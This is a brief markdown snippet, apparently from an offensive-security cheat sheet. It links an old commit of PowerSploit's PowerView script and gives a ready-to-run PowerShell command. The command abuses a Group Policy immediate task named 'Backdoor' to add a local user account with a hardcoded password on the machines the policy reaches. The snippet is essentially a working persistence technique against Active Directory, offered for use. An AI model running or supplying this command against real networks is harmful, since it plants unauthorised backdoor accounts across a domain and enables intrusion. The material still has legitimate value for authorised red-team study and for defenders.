## PowerView Old Version

An old commit from https://github.com/PowerShellMafia/PowerSploit

https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/26a0757612e5654b4f792b012ab8f10f95d391c9/Recon/PowerView.ps1

You can use some functions for GPO immediate Task 

```
New-GPOImmediateTask -Verbose -Force -TaskName 'Backdoor' -GPODisplayName "Backdoor" -Command C:\Windows\System32\cmd.exe -CommandArguments "/c net user backdoor B@ckdoor123 /add"
```


